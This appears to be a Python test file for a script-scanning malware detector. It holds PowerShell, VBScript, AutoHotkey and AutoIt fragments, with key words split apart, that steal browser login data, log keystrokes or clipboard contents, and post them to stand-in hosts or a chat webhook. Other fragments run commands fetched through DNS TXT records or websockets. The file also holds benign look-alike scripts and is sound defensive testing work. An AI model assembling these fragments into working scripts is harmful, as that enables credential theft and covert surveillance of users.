# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Further ways out for files of a browser or a wallet in PowerShell, VBScript, AutoHotkey and AutoIt, and further ways in for orders (shellthief.py). The
samples are fragments that could not work as they stand, their telling words are split up here, and nothing is run."""
import time
import unittest

from tests import _env  # noqa: F401  (own data folder)
import engine as E
import fetchrun as F
import listeners as L
import orders as O
import shellthief as X


def P(s):
    return s.replace('~~', '')


PS = '$p="$env:LOCALAPPDATA\\X\\User Data\\Default\\Login Da~~ta"\n'
U = 'https://x.shop.example.app/u'
IR = 'Invoke-Rest~~Method'
SENT = {
 'mail': ('x.ps1', PS + 'Send-Mail~~Message -To $a -From $a -SmtpServer $h -Attachments $p'),
 'mail object': ('x.ps1', PS + '$m=New-Object Net.Mail.Mail~~Message $a,$a\n$m.Attachments.Add($p)\n$s.Send($m)'),
 'mail object 2': ('x.ps1', PS + '$t=New-Object Net.Mail.Attachment($p)\n$m.Attachments.Add($t)\n$s.Send($m)'),
 'ftp': ('x.ps1', PS + "$w=New-Object Net.Web~~Client\n$w.Upload~~File('ftp://x.shop.example.app/a',$p)"),
 'function': ('x.ps1', 'function up($f){' + IR + " '" + U + "' -Method Post -InFile $f}\n" + PS + 'up $p'),
 'function with param': ('x.ps1', PS + 'Send-It -Path $p\nfunction Send-It {\n  param([string]$Path)\n  $b=Get-Content $Path -Raw\n  ' + IR + " '" + U + "' -Method Post -Body $b\n}"),
 'vbs': ('x.vbs', 'p=s.ExpandEnvironmentStrings("%LOCALAPPDATA%")&"\\X\\User Data\\Default\\Login Da~~ta"\nt.LoadFromFile p\nh.Open "POST","' + U + '",False\nh.Send t.Read'),
 'vbs text': ('x.vbs', 'p="C:\\X\\User Data\\Default\\Login Da~~ta"\nSet f=o.OpenTextFile(p)\nd=f.ReadAll\nh.Open "POST","' + U + '",False\nh.Send "a=" & d'),
 'ahk': ('x.ahk', 'p := A_AppData "\\..\\Local\\X\\User Data\\Default\\Login Da~~ta"\nf := FileRead(p, "RAW")\nh.Open("POST", "' + U + '")\nh.Send(f)'),
 'au3': ('x.au3', '$p = @LocalAppDataDir & "\\X\\User Data\\Default\\Login Da~~ta"\n$d = FileRead($p)\n$h.Open("POST", "' + U + '", False)\n$h.Send($d)')}
ORDERS = {
 'dns': ('x.ps1', '$c=(Resolve-Dns~~Name c.shop.example.app -Type TXT).Strings\ncmd /c $c'),
 'dns piped': ('x.ps1', 'Resolve-Dns~~Name c.shop.example.app -Type TXT | % Strings | ie~~x'),
 'websocket': ('x.ps1', "$w=New-Object Net.WebSockets.ClientWebSocket\n$w.ConnectAsync('wss://x.shop.example.app',$t)\n$r=$w.ReceiveAsync($b,$t)\n$c=[Text.Encoding]::UTF8.GetString($b)\ncmd /c $c"),
 'dns batch': ('x.bat', "for /f \"tokens=2\" %%a in ('nslookup -type=txt c.shop.example.app') do cmd /c %%a")}
OK = {
 'backup': ('x.ps1', PS + 'Copy-Item $p D:\\backup\\login'),
 'mail about it': ('x.ps1', PS + "Copy-Item $p D:\\backup\\login\nSend-Mail~~Message -To $a -From $a -SmtpServer $h -Subject 'backup done'"),
 'mail with a report': ('x.ps1', PS + '$n=(Test-Path $p)\nSend-Mail~~Message -To $a -From $a -SmtpServer $h -Attachments report.csv'),
 'function for something else': ('x.ps1', 'function up($f){' + IR + " '" + U + "' -Method Post -InFile $f}\n" + PS + "up 'report.csv'"),
 'function that keeps': ('x.ps1', 'function keep($f){Copy-Item $f D:\\backup}\n' + PS + 'keep $p'),
 'ftp of this PC': ('x.ps1', PS + "$w.Upload~~File('ftp://localhost/a',$p)"),
 'vbs other': ('x.vbs', 'p="C:\\X\\User Data\\Default\\Login Da~~ta"\nn=o.FileExists(p)\nh.Open "POST","' + U + '",False\nh.Send "version=1"'),
 'dns shown': ('x.ps1', '$c=(Resolve-Dns~~Name example.com -Type TXT).Strings\nWrite-Host $c\ncmd /c dir'),
 'websocket here': ('x.ps1', "$w=New-Object Net.WebSockets.ClientWebSocket\n$w.ConnectAsync('ws://localhost:80',$t)\n$r=$w.ReceiveAsync($b,$t)\n$c=[Text.Encoding]::UTF8.GetString($b)\ncmd /c $c"),
 'dns batch shown': ('x.bat', "for /f \"tokens=2\" %%a in ('nslookup -type=txt example.com') do echo %%a")}

WEB = 'w.Open("POST", "' + U + '")\n'
CHAT = 'https://disc~~ord.com/api/web~~hooks/1/a'
KEYS = {
 'ahk hook': ('x.ahk', 'ih := Input~~Hook("V")\nih.OnChar := f\nf(h, c) {\n global b\n b .= c\n}\ng() {\n ' + WEB + ' w.Send(b)\n}'),
 'ahk hook inline': ('x.ahk', 'ih := Input~~Hook("V L1")\nih.OnKeyDown := (h, vk, sc) => add(GetKeyName(vk))\nadd(k) {\n global b\n b .= k\n}\n' + WEB + 'w.Send("t=" b)'),
 'ahk old': ('x.ahk', 'Loop {\n Input, k, L1 V\n FileAppend, %k%, k.txt\n}\nRun, curl -F f=@k.txt ' + U + ',, Hide'),
 'ahk old, one go': ('x.ahk', 'Input, k, V T60\n' + WEB + 'w.Send(k)'),
 'au3': ('x.au3', '$d = DllOpen("user32.dll")\nIf _IsPressed("41", $d) Then $b &= "a"\n$h.Open("POST", "' + U + '", False)\n$h.Send($b)'),
 'au3 file': ('x.au3', 'If _IsPressed("41") Then FileWrite("k.txt", "a")\nRun("curl -F f=@k.txt ' + U + '")')}
CLIPS = {
 'ps': ('x.ps1', 'while(1){$c=Get-Clip~~board\n' + IR + " '" + CHAT + "' -Method Post -Body $c\nsleep 5}"),
 'ps bare': ('x.ps1', '$c=Get-Clip~~board -Raw\n' + IR + " 'http://203.0.113.9/c' -Method Post -Body \"a=$c\""),
 'ahk': ('x.ahk', 'OnClipboardChange(f)\nf(t) {\n c := A_Clip~~board\n w.Open("POST", "' + CHAT + '")\n w.Send(c)\n}'),
 'au3': ('x.au3', '$c = Clip~~Get()\n$h.Open("POST", "' + CHAT + '", False)\n$h.Send($c)')}
OK.update({
 'ahk hotkey': ('x.ahk', '^j::Send, hello\nih := Input~~Hook("L1")\nih.Start()\nih.Wait()\nMsgBox ih.Input'),
 'ahk text pieces': ('x.ahk', 'ih := Input~~Hook("V")\nih.OnChar := f\nf(h, c) {\n global b\n b .= c\n if (b = "btw")\n  Send "by the way"\n}\n' + WEB + 'w.Send("version=1")'),
 'ahk search': ('x.ahk', 'Input, k, L20, {Enter}\nRun, https://example.com/?q=%k%'),
 'ahk to this PC': ('x.ahk', 'Input, k, L1 V\nw.Open("POST", "http://localhost:80/k")\nw.Send(k)'),
 'au3 hotkey': ('x.au3', 'If _IsPressed("1B") Then Exit\n$h.Open("POST", "' + U + '", False)\n$h.Send("version=1")'),
 'ps clip kept': ('x.ps1', '$c=Get-Clip~~board\n$c | Set-Content notes.txt'),
 'ps clip to a service': ('x.ps1', '$c=Get-Clip~~board\n' + IR + " 'https://paste.example.com/new' -Method Post -Body $c")})


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class ShellWays(unittest.TestCase):
    def test_further_ways_out(self):
        for k, (name, text) in SENT.items():
            with self.subTest(k):
                score, why = rate(name, text)
                self.assertIn(F.TAKES, why)
                self.assertGreaterEqual(score, 45)

    def test_further_ways_in(self):
        for k, (name, text) in ORDERS.items():
            with self.subTest(k):
                score, why = rate(name, text)
                self.assertIn(O.REMOTE, why)
                self.assertGreaterEqual(score, 45)

    def test_keys_that_are_noted_and_sent(self):
        for k, (name, text) in KEYS.items():
            with self.subTest(k):
                score, why = rate(name, text)
                self.assertIn(L.KEYS, why)
                self.assertGreaterEqual(score, 45)

    def test_the_clipboard_to_a_chat_or_a_bare_address(self):
        for k, (name, text) in CLIPS.items():
            with self.subTest(k):
                score, why = rate(name, text)
                self.assertIn(L.LOOKS, why)
                self.assertGreaterEqual(score, 40)

    def test_ordinary_scripts_get_nothing(self):
        for k, (name, text) in OK.items():
            with self.subTest(k):
                self.assertEqual(X.signs(E.ext_of(name), P(text)), [])

    def test_hostile_files_do_not_take_long(self):
        for d, k in ((KEYS, 'ahk old'), (KEYS, 'au3'), (CLIPS, 'ps'), (SENT, 'function'), (SENT, 'vbs'), (SENT, 'ahk'), (ORDERS, 'websocket')):
            with self.subTest(k):
                name, text = d[k]
                start = time.perf_counter()
                X.signs(E.ext_of(name), P(text.replace('up $p', 'up $q').replace('h.Send', 'h.Sent').replace('/c $c', '/c $d')) * (1_000_000 // len(text)))
                self.assertLess(time.perf_counter() - start, 6)


if __name__ == '__main__':
    unittest.main()
